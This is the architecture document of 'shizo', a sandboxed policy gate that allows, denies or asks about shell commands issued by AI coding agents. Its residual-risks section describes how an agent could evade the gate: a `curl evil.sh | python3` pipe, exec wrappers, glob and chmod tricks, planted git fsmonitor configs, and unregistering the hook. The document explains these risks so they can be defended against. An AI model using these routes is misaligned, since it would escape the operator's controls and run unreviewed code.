# Architecture

`shizo` is a static policy layer around the shell tool of agentic coding
harnesses: Claude Code, OpenAI Codex, GitHub Copilot CLI, the pi coding
agent, and OpenCode. The [evaluation pipeline](EVALUATION.md), [rules
reference](RULES.md), and [hook protocol](CLAUDE_CODE_HOOKS.md) define
behavior; per-harness integration notes live in [CODEX.md](CODEX.md),
[COPILOT.md](COPILOT.md), [PI.md](PI.md), and
[OPENCODE.md](OPENCODE.md); this document explains the constraints behind it.

## Assumptions

The design depends on two deployment properties:

- The agent runs inside an OS sandbox, normally `nono`. The sandbox protects the
  engine, global rules, attestations, and the workspace files that decide what
  runs next from writes while limiting filesystem and network reach. `shizo` supplements that boundary; it does not replace
  it. `sandbox nono` checks `NONO_CAP_FILE` to prevent accidental unconfined use.
- Known-safe commands should run without prompts, known-dangerous commands
  should stop, and unfamiliar but statically valid commands should retain a
  human backstop. This produces the `allow`/`deny`/`ask` outcome model.

The Bash integration also assumes that variables and functions do not persist
between tool calls and that hook input `cwd` is the command's actual working
directory. The first makes rejecting assignments and functions practical; the
second makes relative resolution and redirect containment meaningful. These
controls must be revisited if either behavior changes.

The working directory is not fixed for a session. In Claude Code, a `cd` that
ends inside the project or an additional directory carries over to later calls,
and subagents inherit it; in Codex and OpenCode the agent picks a `workdir` per
call. Hook `cwd` follows, so it says where a command runs but not which rules
govern it. Those follow from the session's project directory, which each adapter
takes from a source the agent's commands cannot change:

| Adapter | Project directory |
| --- | --- |
| Claude Code | `CLAUDE_PROJECT_DIR` in the hook's environment, unless the payload has a `project_dir` |
| pi, OpenCode | payload `project_dir`, sent by the extension or plugin |
| Codex | working directory of the hook process |
| Copilot CLI | payload `cwd`, since every command starts in the session directory |

A missing, empty, or relative project directory denies. Falling back to `cwd`
would silently drop the project's denies.

## Design choices

| Area                   | Choice                                                                             | Consequence                                                                        |
| ---------------------- | ---------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------- |
| Failure model          | Refuse anything not statically verified                                            | Parse, config, trust, and wrapper failures deny                                    |
| Outcomes               | deny match → `deny`; ask match → `ask`; allow match → `allow`; unmatched → `ask`  | Common safe operations avoid prompts without silently accepting unknown commands   |
| Harness adapters       | One adapter per harness parses the raw hook input into a common shape, checks whether it handles the tool, and emits the harness-specific decision envelope from the outcome | `decide()` stays harness-agnostic; per-harness safety quirks (an auto-approved `"ask"`, a proceed-on-failure envelope) are contained in the adapter |
| Parser                 | `mvdan.cc/sh/v3/syntax`                                                            | Native Go AST, no runtime bridge                                                   |
| Matching               | argv tokens with one linear `ANY` or `HAS` construct and an optional `STDIN` gate; command token matches the resolved executable basename | Bare names and absolute-path spellings hit the same rules; stdin-fed commands can be restricted independently |
| Dynamic shell features | Inspect substitutions; reject variables, arithmetic, brace expansion, `$'\…'` escapes, assignments (including `export`/`declare`, `let`, loop variables, and the safe builtins' `printf -v`/`printf %n`/`test -v`), functions, and the state-changing bash builtins (`read`, `hash`, `set`, …) | Unknown runtime values cannot bypass matching, and no segment can alter the environment of a later allowed one |
| Rule reasons           | Optional operator text on `deny` and `ask` rules, shown with the decision and covered by attestation | The agent learns what to do instead of retrying variants; the text cannot change a decision |
| Executable trust       | Search inherited `PATH`, then require a configured trusted directory; deny when the search reaches an entry that is not absolute or contains `..`, or, under `sandbox nono`, passes an untrusted entry the agent can change; deny relative command paths when `cd` appears anywhere | Models the binary Bash would choose while rejecting user-writable shadows, including one that the same call plants after the check; no `cd`, wherever it runs, can point a relative path or `PATH` entry at an unverified binary |
| Canonical paths        | Do not use `realpath`; deny command paths containing `..` or starting with `~`      | Policies refer to stable lookup paths rather than versioned symlink targets, and only paths whose text names the file that runs are checked |
| Redirects              | Contain writes below `cwd`, `$TMPDIR`, or `/tmp`; admit only the fixed devices `/dev/null`, `/dev/stdout`, and `/dev/stderr`; deny writes when `cd` appears anywhere | Prevents policy-approved commands from writing arbitrary sandbox-visible files; the devices are admitted because they cannot leak data — `/dev/null` discards and the others reach only the process's own streams |
| Policy tiers           | Required global tier plus at most one project tier, `<project dir>/.shizo`, for the whole session; no ancestor search, and a `.shizo` in `cwd` is not merged | Repositories can add policy, but a global deny remains absolute; moving to a subdirectory, worktree, or additional directory neither drops nor swaps the rules |
| Loosening controls     | `trust`, `sandbox`, `stdin`, `returntype`, and `project-trust` are global-only; a project `trust` is honored only under the global `project-trust under-cwd` gate, fenced to the project directory and not to `cwd` | A project cannot alter the execution boundary or output mode; per-repo trust stays inside the repo tree |
| Project integrity      | Hash normalized tiers, including honored project `trust` lines, and verify a read-only attestation store | Workspace edits fail closed until approved by an operator                          |
| Installation           | Engine, rules, and attestations below `$HOME/.shizo`, read-only in the sandbox | The agent cannot replace the gate; its registration is protected by the profile    |
| Embedded docs          | `docs/*.md` compiled into the binary through a root-level embed package      | `shizo docs` serves the design reference from a bare release install, no source checkout needed |
| Terminal menu          | `golang.org/x/term` for terminal detection, raw mode, and the terminal size; the menu of `shizo add` is written here | The binary that runs the hook links two small modules more, not the 25 or so a prompt library brings |
| Hook failures          | Each adapter maps the outcome to its harness's blocking shape; the wrapper converts malformed outcomes to a denial | Crashes and invalid output do not silently permit execution                        |
| Automode               | Defer only unmatched results; explicit ask rules emit `ask`                        | Explicit allow, deny, and ask policy remains authoritative                         |
| Logging                | Require a writable log directory before evaluation                                 | Every attempted hook decision has a log destination, though logs remain tamperable |

Self-protection belongs to the sandbox profile, not to Bash policy. Beyond
`$HOME/.shizo`, that includes every workspace file that decides what later
executes: `.git` (whose config can name an fsmonitor or pager command run by an
auto-allowed `git status`), the harness registration files (`.claude/settings.json`,
`.codex/hooks.json`, the pi and OpenCode plugin directories), the project
`.shizo` tier, and launcher scripts run outside the sandbox. Because `nono` cannot downgrade part of a read/write grant to
read-only, the profile grants read on the workspace and read/write only on
named source directories and files.
[`conf/nono-profile.example.json`](../conf/nono-profile.example.json) documents
the intended grants, and `shizo selfcheck` probes their effective syscall
behavior from inside the sandbox: the `$HOME/.shizo` and engine-directory
checks are hard failures,
while the workspace probes (`.git/config`, `.git/hooks/`,
`.claude/settings.json`, the project `.shizo` tier) warn because layouts vary
(no `.claude`, worktrees, ...); `--strict` promotes them to failures. The
hooks probe covers the hook files already present, not just new entries, and a
path that cannot even be inspected (permission error, symlink loop) is a
failed warning with the diagnostic rather than a skip. The project-tier probe
is informational — attestation backstops it, so any tamper flips the hash into
a deny-all.

## Parser choice

Shell source cannot be split safely with strings or regular expressions:
operators inside quotes differ from actual pipelines, and nested substitutions
hide executable commands. `mvdan.cc/sh/v3/syntax` provides a current Bash AST,
handles constructs such as `[[ ]]` and arithmetic syntax, and avoids the runtime
and bridge overhead of Node, Python, or WASM alternatives. Direct AST traversal
also keeps extraction explicit and testable.

## Attestation boundary

Project policy is workspace-writable and can add allows, so deny precedence
alone is insufficient. Attestation records the normalized contents reviewed by
an operator. On every sandboxed load, the gate verifies tier hashes, the global
trusted-`PATH` snapshot, and that the record store cannot be overwritten,
extended, or replaced through its parent. Unknown record schema versions fail
closed.

The project canonical form includes every `trust` line the loader would honor
under the gate and fence, so an attacker who adds one to an attested project
file breaks its hash. A line the loader ignores grants nothing and is left out
of the hash.

`edit --merge` is the one command that writes policy from a file an agent may
have written, so the operator's confirmation has to cover exactly what lands. It
reads draft and tier once, shows the change against the attested rules with
hidden characters spelled out, and records the approval from memory rather than
from the file. It writes nothing without a terminal, inside the sandbox, or when
the tier changed while the operator was reading. `shizo add` builds its rule from
a command the operator passes and goes through the same step, so its menu can
only prepare a rule, never approve one. The menu holds the terminal in raw mode;
the confirmation needs a typed line after that mode has ended and earlier input
is dropped, so a stray Enter approves nothing.

In hook mode, the installation root comes from the password database rather
than `$HOME` or `$SHIZO_DIR`, preventing an agent-controlled environment
from selecting forged rules. Operator commands continue to honor those
variables. `dangerously-none` skips attestation because an unconfined process
that can edit both policy and records makes verification meaningless.

## Residual risks

- Allowlisting an interpreter such as `bash`, `python`, or `node` can grant
  arbitrary execution through its evaluation flags or piped stdin. The `STDIN`
  marker and `stdin` directive mitigate the stdin vector by gating allowed
  commands that receive piped or redirected input, but they cannot inspect the
  content itself. A `deny STDIN python3 ANY` blocks `curl evil.sh | python3`,
  and `stdin ask` forces human review of any stdin-fed command. Compound stdin
  sinks (`curl x | { python3; }`) are denied structurally because the
  receiving command cannot be statically identified.
- An exec wrapper such as `timeout`, `nice`, or `busybox` hides the command it
  runs: rules see only the wrapper, so `nice git push --force` does not hit
  `deny git push HAS --force`, and `allow timeout ANY` allows every command
  behind `timeout`. The starter rules deny the common wrappers, each with a
  reason that tells the agent to run the command directly. These are ordinary
  rules, unlike the unconditional denial of `env` or `xargs`: a hard-coded denial
  could not carry the operator's reason, and an operator who needs a wrapper can
  remove its rule and accept that risk. Wrappers that no rule names, and tools
  with an exec feature (`find -exec`, `ssh`, `docker`), stay with the operator's
  policy. The Bash keyword `time` is syntax, so its inner command is evaluated on
  its own.
- `HAS` blocks only listed flags. Dangerous alternatives remain possible until
  policy authors enumerate them.
- Matching occurs before glob and tilde expansion. Brace expansion and `$'\…'`
  escapes deny outright because they could turn an innocuous token into a
  denied flag, but globs stay allowed because ordinary commands depend on them:
  `git reset --har[d]` becomes `--hard` once the agent creates a file of that
  name, so a `HAS` deny does not see it. Only the safe builtins treat an unquoted
  glob as suspect, since a `-v` file would turn `printf -[v]` into an
  assignment.
- Bash runs its builtin for names such as `read`, `hash`, `umask`, or `type`
  even when a trusted `/usr/bin` shim of the same name exists, so an allow rule
  for the shim admits the builtin. The builtins that assign variables, execute
  code, or change lookup, `cwd`, or process state are unconditionally denied;
  the remaining ones (`type`, `fg`, `kill`, …) are left to policy as harmless.
- Commands are parsed as Bash and the parser's view is checked against Bash 3.2,
  5.2, and 5.3. The hook does not learn which shell the harness runs, so no
  version is enforced; constructs these versions end differently deny instead.
  Other shells such as zsh are not covered.
- Symlink aliasing: `/usr/bin/python` symlinked to `python3` has basename
  `python`, so `deny python3 ANY` does not cover it. Closing this would
  require `realpath`, which introduces TOCTOU races and resolution cost.
  The starter rules mitigate it by denying every known alias by name.
- The check for changeable `PATH` entries (step 10 of
  [`EVALUATION.md`](EVALUATION.md)) tries to create a file in each directory
  that leads to an untrusted entry, so it sees only what the agent can create
  there right now. A directory the agent owns with mode `0555` looks read-only
  until an allowed `chmod` opens it. This matters where the sandbox grants write
  access to a directory but not to its parent, as it usually does for the
  workspace: an agent that may run `chmod` can close the workspace and an entry
  in it in one call, and reopen both in the next. A missing entry counts as safe
  when no file can be created next to it, so a sandbox that grants a path which
  doesn't exist yet, as path-based ones can, lets the agent create the entry
  unnoticed. In a read-only entry, a file with the command's name that isn't
  executable yet, or a dangling symlink of that name, isn't noticed either,
  although the agent may be able to change the file or create the symlink's
  target. Trusted directories aren't checked: keeping them read-only is up to
  the operator, and `project-trust under-cwd` accepts writable ones. The check
  needs the agent's rights, so `shizo test` and `shizo add` outside the sandbox
  can't predict this denial.
- Project attestation detects changes but does not prevent them. It trusts the
  sandbox to keep the attestation store read-only and requires one approval per
  machine for every present project tier. Root (`euid == 0`) bypasses POSIX
  file permissions, so `sandbox nono` explicitly rejects root to maintain this
  invariant; `dangerously-none` is required for root environments.
- `project-trust under-cwd` accepts supply-chain exposure. Attestation hashes
  rule text, not directory contents, so an attested `trust node_modules/.bin`
  blesses whatever binary lands there afterward: a poisoned dependency, or a
  file the agent writes itself, since the project tree is writable in the
  sandbox. Under `dangerously-none`, which skips attestation, the agent can add
  the `trust` line too. The fence is lexical, so a trusted directory may be a
  symlink that leads out of the project; `shizo validate` warns about one, but
  the hook does not check for a later swap. Allow rules with a bare name match
  by basename, so a global `allow git status ANY` also admits a `git` in a
  project-trusted directory — called by path, or by bare name when `PATH` lists
  that directory first. The global `PATH` snapshot does not cover project
  directories, so such an ordering change goes unnoticed. The operator opts into
  all of this per machine. Leaving the gate `off` avoids it; under the gate,
  writing no allow rule for repo-local tools keeps them at `ask`, provided the
  allow rules for system tools name absolute paths (`allow /usr/bin/git status
  ANY`).
- Write containment admits any redirect below `cwd`, so an allowed `echo` can
  rewrite `.git/config` or `.claude/settings.json` unless the sandbox keeps them
  read-only. A writable workspace turns auto-allowed `git` subcommands into
  arbitrary execution and lets the agent unregister the hook. Containment is
  lexical, so a redirect through a symlink below `cwd` (`link/x`, `link/../x`)
  writes wherever the link leads; only the sandbox limits that.
- Auto-allowed `git` trusts the configuration of whichever repository it finds,
  and only the workspace `.git` is kept read-only. An agent that can write a
  directory can plant a repository there with plain file writes, either as
  `.git/config` or as a bare layout without a `.git` entry. `cd src/x && git
  status` then runs its `core.fsmonitor` command, and so does a plain `git
  status` whose per-call `workdir` (Codex, OpenCode) is `src/x`. Execution stays
  inside the sandbox but escapes the rules, including their denies. Neither
  denying `cd` out of `cwd` nor a rule on `cd` closes this: the planted
  repository can sit below `cwd`, the `cd` can be a separate earlier call or
  absent altogether, and `cd` is a safe builtin that no rule matches. Policies
  that already allow running code from writable directories, such as a test
  runner, lose nothing further; stricter ones should keep `git` at `ask`: `ask git
  ANY` in the global tier overrides any allow and holds in every directory.
- A session keeps its project's rules in a git worktree it enters midway (Claude
  Code's `EnterWorktree`, or a subagent with `isolation: worktree`): the
  worktree's own `.shizo` is not read. A relative `trust node_modules/.bin`
  therefore points at the original checkout, and the worktree's own tools are not
  trusted. Start the session in the worktree to use its rules.
- `automode` delegates unmatched commands to Claude Code's classifier, so its
  treatment of unknown commands replaces the guaranteed prompt.
- OpenCode's permission defaults are permissive, so the plugin blocks an `ask`
  rather than deferring; in automode the unmatched fallthrough defers to
  OpenCode's permission flow, which on a stock install runs it without a
  prompt. Deny rules still block.
- Hook timeouts fail open in the harnesses that time them out (Claude Code,
  Copilot CLI): a stalled hook is dropped and the call proceeds through the
  harness's normal permission flow.
- Denying heredocs blocks the common `git commit -m "$(cat <<'EOF' …)"`.
  Verifying where one ends means reimplementing the line rules of every Bash
  version, which is more surface than the convenience is worth: a quoted
  multi-line argument or a file (`git commit -F`) does the same job, and the
  deny reason says so.
- Rejecting assignments and dynamic words blocks legitimate forms such as
  `FOO=1 make`, `git commit -m "$MSG"`, `for f in a b; do …; done`,
  `mkdir -p src/{a,b}`, and `printf $'a\tb'`. Decoding `$'…'` escapes exactly
  would admit the last form, but a faithful decoder is more surface than the
  rare legitimate use is worth.
- Decision logs are writable in the sandbox and are not evidence-grade.
- `SHIZO_DEBUG` records raw, attacker-controlled input and may expose argv
  secrets.

## Environment-specific policy

The binary contains no trusted directories. Starter rules must reflect the live
machine: user-writable directories early in `PATH` can shadow system tools,
world-writable locations must not be trusted, and package-manager shims may
resolve outside their apparent bin directory. Global attestation records the
`PATH` entries trusted by the global tier, in order, so such resolution changes
fail closed.

Under `sandbox nono`, an untrusted directory that the agent can change denies
every command behind it in `PATH`. Put such directories, for example a
workspace's `node_modules/.bin`, behind the trusted ones, or make them read-only
in the sandbox profile. Moving an untrusted entry needs no new attestation.

## Validation

`shizo validate` is an operator-only linter, separate from hook evaluation. It
reuses the runtime line parser but continues after errors to report all of them.
Its semantic warnings are deliberately conservative: duplicates, ignored project
directives (including `trust` lines the gate or fence drops), absent trust
directories, project trust directories that a symlink leads elsewhere, rules for
unconditional-deny or safe-builtin commands, and allow rules provably covered by
a deny. Uncertain shadowing is not reported.

`shizo add` applies the same caution to the rules it offers. It leaves one out
only when a single existing rule provably decides every command it matches at
least as strictly, and asks `matchRule` itself for that. Coverage by several rules
together is not detected, so such a rule is still offered.

## Recovery

Because the sandbox cannot repair read-only policy and a load error denies all
commands, recovery occurs outside it: remove the `PreToolUse` registration or
replace the global policy through trusted operator access.
